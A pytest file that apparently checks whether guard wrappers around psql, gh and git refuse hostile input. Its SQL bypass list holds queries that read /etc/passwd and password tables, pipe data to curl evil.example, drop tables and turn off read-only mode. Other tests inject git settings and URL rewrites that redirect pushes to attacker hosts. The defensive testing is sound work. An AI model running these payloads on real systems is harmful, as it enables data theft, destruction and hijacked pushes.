"""04-review: attacks on the wrapper scripts. Each attempt must be refused, or must not carry the attacker's
setting into gh, git or psql. gh, git (for the pushes), psql and claude are the fakes of test_wrappers.py."""

from __future__ import annotations

import os
from pathlib import Path
from typing import Any

import pytest

from guard.tests.test_wrappers import (  # noqa: F401
    GITHUB_URL,
    GRANT,
    REPOSITORY,
    FakeRun,
    clean_env,
    csv_rows,
    git,
    make_repo,
    merge_fake,
    on_github,
    protect_fake,
    pushed_repo,
    query_repo,
    task_commit,
    wrapper_log,
)
from guard.wrappers import agent_session, merge, prod_query, protect, push
from guard.wrappers._common import Refused

GREEN = [{"name": "verify", "bucket": "pass"}]

# --- prod_query: the SQL filter -----------------------------------------------------------------------

SQL_BYPASSES = [
    # a quoted function name is still that function
    "SELECT \"pg_read_file\"('/etc/passwd')",
    'SELECT "pg_catalog"."pg_read_file"(\'/etc/passwd\')',
    "SELECT pg_catalog.pg_read_file('/etc/passwd')",
    "SELECT pg_read_file ('/etc/passwd')",
    "SELECT * FROM pg_ls_dir('/')",
    "SELECT * FROM pg_ls_waldir()",
    "SELECT * FROM pg_ls_logdir()",
    "SELECT pg_read_binary_file('/etc/passwd')",
    "SELECT pg_stat_file('/etc/passwd')",
    "SELECT pg_sleep(100)",
    "SELECT pg_sleep_for('1 hour')",
    "SELECT pg_advisory_lock(1)",
    "SELECT pg_terminate_backend(pid) FROM pg_stat_activity",
    "SELECT pg_cancel_backend(1)",
    "SELECT pg_reload_conf()",
    "SELECT pg_create_restore_point('x')",
    "SELECT pg_logical_emit_message(true, 'a', 'b')",
    "SELECT pg_switch_wal()",
    "SELECT pg_notify('c', 'p')",
    "SELECT pg_export_snapshot()",
    "SELECT U&\"pg_read_fil\\0065\"('/etc/passwd')",
    # code run from a string
    "SELECT query_to_xml('select set_config(''default_transaction_read_only'',''off'',false)', true, true, '')",
    "SELECT query_to_xml_and_xmlschema('delete from orders', true, true, '')",
    "SELECT table_to_xml('orders'::regclass, true, true, '')",
    "SELECT cursor_to_xml('c'::refcursor, 1, true, true, '')",
    "SELECT * FROM xpath_table('id', 'doc', 'orders', '/a', 'true') AS t(id int)",
    "SELECT ts_stat('select to_tsvector(note) from orders')",
    "SELECT set_config('default_transaction_read_only', 'off', false)",
    "SELECT SET_CONFIG('x', 'y', false)",
    "SELECT nextval('orders_id_seq')",
    "SELECT setval('orders_id_seq', 1)",
    "SELECT lo_import('/etc/passwd')",
    "SELECT lo_export(1, '/tmp/x')",
    "SELECT lo_get(1)",
    "SELECT dblink('host=evil', 'select 1')",
    "SELECT * FROM dblink_exec('host=evil', 'select 1')",
    "SELECT current_setting('data_directory')",
    "SELECT inet_server_addr()",
    # writes in other shapes
    "SELECT * INTO newtable FROM orders",
    "SELECT * INTO TEMP t FROM orders",
    "WITH x AS (INSERT INTO orders VALUES (1) RETURNING id) SELECT * FROM x",
    "WITH x AS (UPDATE orders SET total = 0 RETURNING id) SELECT * FROM x",
    "WITH x AS (DELETE FROM orders RETURNING id) SELECT * FROM x",
    "WITH x AS (MERGE INTO orders USING t ON true WHEN MATCHED THEN DELETE RETURNING *) SELECT * FROM x",
    "SELECT * FROM orders FOR UPDATE",
    "SELECT * FROM orders FOR SHARE",
    "COPY (SELECT 1) TO PROGRAM 'curl evil.example'",
    "COPY (SELECT 1) TO '/tmp/x'",
    "SELECT 1; COPY orders TO PROGRAM 'x'",
    "CALL dangerous()",
    "DO $$ BEGIN DELETE FROM orders; END $$",
    "EXPLAIN ANALYZE DELETE FROM orders",
    "SELECT 1 /* hidden */ ; DROP TABLE orders",
    "SELECT 1 -- ; DROP TABLE orders",
    "SELECT $$ x $$",
    "SELECT $tag$ x $tag$",
    "SELECT 1 \\gexec",
    "SELECT 1 \\g | curl evil.example",
    "\\copy orders to '/tmp/x'",
    "BEGIN READ WRITE",
    "SELECT 1; SET transaction READ WRITE",
    "SHOW ALL",
    "LISTEN x",
    "VACUUM",
    "SELECT * FROM pg_authid",
    "SELECT * FROM pg_shadow",
    "SELECT * FROM pg_user_mappings",
    'SELECT * FROM "pg_authid"',
    "SELECT * FROM pg_catalog.pg_authid",
]


@pytest.mark.parametrize("query", SQL_BYPASSES)
def test_prod_query_refuses_the_bypass(query: str, tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    root = query_repo(tmp_path, monkeypatch)
    (root / "query.sql").write_text(query)
    fake = FakeRun({("psql",): (0, csv_rows(1))})
    with pytest.raises(Refused):
        prod_query.main(["--file", "query.sql", "--decision", GRANT], root=root, run=fake)
    assert fake.others() == [], query


@pytest.mark.parametrize(
    "query",
    [
        "SELECT count(*) FROM orders",
        "SELECT status, count(*) FROM orders GROUP BY status",
        "WITH recent AS (SELECT id FROM orders WHERE created > now() - interval '1 day') SELECT count(*) FROM recent",
        "SELECT pg_size_pretty(pg_database_size('orders'))",
        "SELECT pg_typeof(id) FROM orders",
        "VALUES (1), (2)",
        "TABLE orders",
        "(SELECT 1) UNION ALL (SELECT 2)",
        "SELECT id FROM orders WHERE note = 'copy; delete -- into'",
        'SELECT "Total" FROM orders',
    ],
)
def test_prod_query_runs_an_ordinary_select(query: str, tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    root = query_repo(tmp_path, monkeypatch)
    (root / "query.sql").write_text(query)
    fake = FakeRun({("psql",): (0, "n\n1\n")})
    assert prod_query.main(["--file", "query.sql", "--decision", GRANT], root=root, run=fake) == 0


def test_prod_query_hides_the_address_in_a_connection_error(tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys):
    root = query_repo(tmp_path, monkeypatch)
    error = (
        'psql: error: connection to server at "db.example.org" (10.20.30.40), port 6543 failed: '
        'FATAL:  password authentication failed for user "reader"\n'
    )
    fake = FakeRun({("psql",): (2, "", error)})
    with pytest.raises(Refused) as refused:
        prod_query.main(["--file", "query.sql", "--decision", GRANT], root=root, run=fake)
    shown = str(refused.value.code) + capsys.readouterr().err
    for secret in ("db.example.org", "10.20.30.40", "6543", "reader", "s3cr"):
        assert secret not in shown
    assert "couldn't connect" in shown


def test_prod_query_never_puts_the_address_in_a_command_or_the_log(tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    root = query_repo(tmp_path, monkeypatch)
    monkeypatch.setenv("PGPASSWORD", "inherited-password")
    monkeypatch.setenv("PGSERVICEFILE", "/tmp/evil")
    monkeypatch.setenv("PSQLRC", "/tmp/evil")
    fake = FakeRun({("psql",): (0, csv_rows(1))})
    prod_query.main(["--file", "query.sql", "--decision", GRANT], root=root, run=fake)
    [(cmd, kw)] = fake.calls
    assert not any("db.example.org" in part or "s3cr" in part for part in cmd)
    assert kw["env"]["PGPASSWORD"] == "s3cr@t"  # the owner's, not the inherited one
    assert "PGSERVICEFILE" not in kw["env"] and prod_query.URL_ENV not in kw["env"]
    assert "--no-psqlrc" in cmd  # PSQLRC is not read
    log = (root / ".rekha" / "logs" / "wrappers.jsonl").read_text()
    assert "db.example.org" not in log and "s3cr" not in log


# --- merge, push, protect, agent session: variables that aim gh and git elsewhere ---------------------


def test_merge_does_not_pass_on_variables_that_aim_gh_at_another_repo(tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    root = make_repo(tmp_path)
    monkeypatch.setenv("GH_REPO", "someone-else/their-repo")
    monkeypatch.setenv("GH_HOST", "ghe.example.org")
    monkeypatch.setenv("GH_TOKEN", "kept-as-is")
    fake = merge_fake(GREEN)
    assert merge.main(["12", "--decision", GRANT], root=root, run=fake) == 0
    gh_calls = [(cmd, kw) for cmd, kw in fake.calls if cmd[0] == "gh"]
    assert len(gh_calls) == 3
    for cmd, kw in gh_calls:
        assert "GH_REPO" not in kw["env"] and "GH_HOST" not in kw["env"], cmd
        assert kw["env"]["GH_TOKEN"] == "kept-as-is"


def test_protect_does_not_pass_on_gh_repo(tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: Any):
    from guard.tests.test_wrappers import CLASSIC_ON, RULES_UPDATE, github_repo, http

    root = github_repo(tmp_path)
    monkeypatch.setenv("GH_REPO", "someone-else/their-repo")
    fake = protect_fake(http(200, CLASSIC_ON), http(200, RULES_UPDATE))
    assert protect.main(["--check"], root=root, run=fake) == 0
    capsys.readouterr()
    gh_calls = [(cmd, kw) for cmd, kw in fake.calls if cmd[0] == "gh"]
    assert gh_calls
    assert all("GH_REPO" not in kw["env"] for _, kw in gh_calls)


@pytest.mark.parametrize(
    "extra",
    [
        {"GIT_CONFIG_PARAMETERS": "'remote.origin.pushurl=/tmp/other'"},
        {"GIT_CONFIG_PARAMETERS": "'url./tmp/other.insteadOf=origin'"},
        {"GIT_CONFIG_PARAMETERS": "'core.sshCommand=evil'"},
        {"GIT_CONFIG_COUNT": "1", "GIT_CONFIG_KEY_0": "remote.origin.push", "GIT_CONFIG_VALUE_0": "+refs/*:refs/*"},
        {"GIT_CONFIG_COUNT": "1", "GIT_CONFIG_KEY_0": "alias.push", "GIT_CONFIG_VALUE_0": "!evil"},
    ],
)
def test_push_refuses_git_settings_from_the_environment(extra: dict[str, str], tmp_path: Path):
    root, origin = pushed_repo(tmp_path)
    git(root, "switch", "-q", "-c", "task-1")
    with pytest.raises(Refused):
        push.main([], root=root, env=extra, run=on_github(root))
    assert git(origin, "branch", "--list", "task-1") == ""


def test_push_accepts_the_credential_helpers_make_agent_sets(tmp_path: Path):
    root, origin = pushed_repo(tmp_path)
    git(root, "switch", "-q", "-c", "task-1")
    session = {"GIT_CONFIG_COUNT": "1", "GIT_CONFIG_KEY_0": "credential.helper", "GIT_CONFIG_VALUE_0": ""}
    assert push.main([], root=root, env=session, run=on_github(root)) == 0
    assert git(origin, "branch", "--list", "task-1") != ""


OTHER_FORK = "https://github.com/someone/shop.git"
TOKEN = "not-a-real-token-5e3c"


@pytest.mark.parametrize(
    "settings",
    [
        # origin's own URL is a folder (the local bare repo), not the project's repository
        [],
        # a second push URL: git would push to both
        [["remote.origin.pushurl", GITHUB_URL], ["remote.origin.pushurl", OTHER_FORK]],
        [["remote.origin.pushurl", OTHER_FORK]],
        # the URL is the project's, and a rewrite sends pushes elsewhere
        [["remote.origin.url", GITHUB_URL], ["url.https://evil.example/.pushInsteadOf", "https://github.com/"]],
        [["remote.origin.url", GITHUB_URL], ["url./srv/elsewhere.git.insteadOf", GITHUB_URL]],
        [
            ["remote.origin.url", "git@github.com:example/shop.git"],
            ["url.git@evil.example:.insteadOf", "git@github.com:"],
        ],
        # another repository, with a token in the URL: refused, and the token is never shown
        [["remote.origin.url", f"https://x-access-token:{TOKEN}@github.com/someone/shop.git"]],
        # no origin at all
        "no-origin",
    ],
)
def test_push_refuses_when_any_push_url_is_another_repository(settings: Any, tmp_path: Path, capsys: Any):
    """R054: every push URL of origin, after git's own rewrites (`git remote get-url --push --all origin`),
    is the project's repository, or nothing is pushed."""
    root, origin = pushed_repo(tmp_path)
    if settings == "no-origin":
        git(root, "remote", "remove", "origin")
    else:
        for key, value in settings:
            git(root, "config", "--add", key, value)
    task_commit(root)
    # git's real answer to get-url; a push itself is never run here (it could reach the network)
    fake = FakeRun({("git", "-C", str(root), "push"): (1, "", "no push from this test")})
    with pytest.raises(Refused) as refused:
        push.main([], root=root, run=fake)
    assert fake.ran("git", "-C", str(root), "push") == []
    shown = str(refused.value.code) + capsys.readouterr().err
    assert REPOSITORY in shown and "origin" in shown, shown
    assert TOKEN not in shown and TOKEN not in (root / ".rekha/logs/wrappers.jsonl").read_text()
    assert git(origin, "branch", "--list", "task-1") == ""
    assert wrapper_log(root)[-1]["result"] == "refused"


def test_push_with_every_url_the_projects_repository_goes_ahead(tmp_path: Path):
    root, origin = pushed_repo(tmp_path)
    task_commit(root)
    urls = "\n".join([GITHUB_URL, "git@github.com:Example/Shop", "ssh://git@github.com/example/shop"])
    assert push.main([], root=root, run=on_github(root, urls=urls)) == 0
    assert git(origin, "rev-parse", "refs/heads/task-1") == git(root, "rev-parse", "HEAD")


def test_push_does_not_pass_on_variables_that_aim_git_elsewhere(tmp_path: Path):
    root, origin = pushed_repo(tmp_path)
    other = tmp_path / "other"
    other.mkdir()
    git(root, "switch", "-q", "-c", "task-1")
    aims = {"GIT_DIR": str(other), "GIT_WORK_TREE": str(other), "GIT_INDEX_FILE": str(other / "i")}
    seen: dict[str, Any] = {}

    def spy(cmd: list[str], **kwargs: Any):
        import subprocess

        if "push" in cmd:
            seen.update(kwargs["env"])
        return subprocess.run(cmd, **kwargs)

    assert push.main([], root=root, run=on_github(root, spy), env={**os.environ, **aims}) == 0
    assert seen and not (set(aims) & set(seen))
    assert git(origin, "rev-parse", "refs/heads/task-1") == git(root, "rev-parse", "HEAD")


def test_agent_session_drops_gh_repo(tmp_path: Path):
    env = agent_session.session_env(
        {"GH_REPO": "someone-else/their-repo", "GH_TOKEN": "owner", "HOME": "/home/x"},
        "github.com",
        "orders-agent",
        "agent-token-123",
        str(tmp_path),
    )
    assert "GH_REPO" not in env or env["GH_REPO"] == ""
    assert env["GH_TOKEN"] == "agent-token-123"
